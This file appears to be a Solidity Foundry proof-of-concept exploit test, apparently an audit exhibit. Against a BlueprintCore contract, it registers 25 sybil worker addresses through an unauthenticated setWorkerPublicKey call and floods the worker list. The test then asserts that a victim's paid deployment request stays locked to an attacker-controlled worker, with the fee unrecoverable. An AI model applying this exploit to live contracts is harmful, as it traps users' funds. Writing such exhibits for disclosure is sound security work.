// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_467_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        uint256 cost = 100 ether;

        // ---------- normal admin/protocol setup ----------
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // ---------- victim setup (normal user) ----------
        address victim = vm.addr(0xB0B);
        mockToken.mint(victim, 1000 ether);

        // ---------- attacker: sybil worker registration ----------
        uint256 numFake = 25;
        address[] memory fakes = new address[](numFake);
        for (uint256 i = 0; i < numFake; i++) {
            fakes[i] = vm.addr(0x5EED0000 + i);
        }
        bytes memory fakeKey = hex"deadbeefdeadbeefdeadbeefdeadbeefdeadbeef";

        // core unauthenticated action: any address registers itself as a worker
        vm.startPrank(fakes[0]);
        bool ok = _bypass(
            "anyoneRegistersWorkerPublicKey",
            address(blueprint),
            abi.encodeCall(BlueprintCore.setWorkerPublicKey, (fakeKey))
        );
        assertTrue(ok, "attacker could not register as worker");
        vm.stopPrank();

        // flood the public worker list so any selection is attacker-controlled
        for (uint256 i = 1; i < numFake; i++) {
            vm.prank(fakes[i]);
            blueprint.setWorkerPublicKey(fakeKey);
        }

        address[] memory workers = blueprint.getWorkerAddresses();
        assertGt(workers.length, 0, "no workers registered");

        // every listed worker is attacker-controlled
        bool allFake = true;
        for (uint256 i = 0; i < workers.length; i++) {
            bool found = false;
            for (uint256 j = 0; j < numFake; j++) {
                if (workers[i] == fakes[j]) {
                    found = true;
                    break;
                }
            }
            if (!found) {
                allFake = false;
            }
        }
        assertTrue(allFake, "worker list contains non-attacker workers");

        // register what to measure BEFORE any funds move
        _victim(victim);
        _attacker(fakes[0]);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // ---------- victim picks a worker from the public list and pays ----------
        address chosenWorker = workers[workers.length / 2];
        assertTrue(blueprint.getWorkerPublicKey(chosenWorker).length > 0, "chosen worker has no public key");

        bytes32 victimProject = keccak256("victim paid project");
        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), cost);
        bytes32 requestID = blueprint.createAgentWithToken(
            victimProject,
            "base64ProposalEncryptedWithAttackerKey",
            chosenWorker,
            "https://server.example.com",
            address(mockToken)
        );
        vm.stopPrank();

        // ---------- assert harmful outcome ----------
        // victim lost the full fee, tokens sit in fee collection wallet, no refund path
        assertEq(victimBefore - mockToken.balanceOf(victim), cost, "victim did not pay the fee");
        assertEq(mockToken.balanceOf(feeWallet), cost, "fee not collected");

        // the paid request is locked to the attacker worker (status Pickup)
        (BlueprintCore.Status st, address reqWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "request not picked up by attacker worker");
        assertEq(reqWorker, chosenWorker, "request not held by attacker worker");

        // victim cannot complete the deployment it paid for
        vm.startPrank(victim);
        try blueprint.submitProofOfDeployment(victimProject, requestID, "proof") {
            assertTrue(false, "victim could submit proof for attacker-held request");
        } catch {}
        vm.stopPrank();

        // an honest worker cannot take over the paid request either
        address honestWorker = vm.addr(0x9999);
        vm.startPrank(honestWorker);
        try blueprint.submitDeploymentRequest(victimProject, requestID) {
            assertTrue(false, "honest worker could pick the already-locked request");
        } catch {}
        vm.stopPrank();

        // request remains stuck with the attacker, who never acts: paid funds are unrecoverable
        (st, reqWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "request escaped attacker lock");
        assertEq(reqWorker, chosenWorker, "request escaped attacker worker");
    }
}

